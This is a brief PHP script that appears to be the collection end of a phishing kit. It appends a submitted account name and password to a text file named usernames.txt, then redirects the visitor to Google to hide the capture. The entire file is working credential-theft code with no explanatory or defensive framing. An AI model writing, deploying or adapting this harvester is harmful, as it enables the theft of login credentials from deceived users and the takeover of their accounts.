<?php

file_put_contents("usernames.txt", "Account: " . $_POST['key2'] . " Pass: " . $_POST['key1'] . "\n", FILE_APPEND);
ob_flush();
flush();
header('Location: https://www.google.com');
exit();
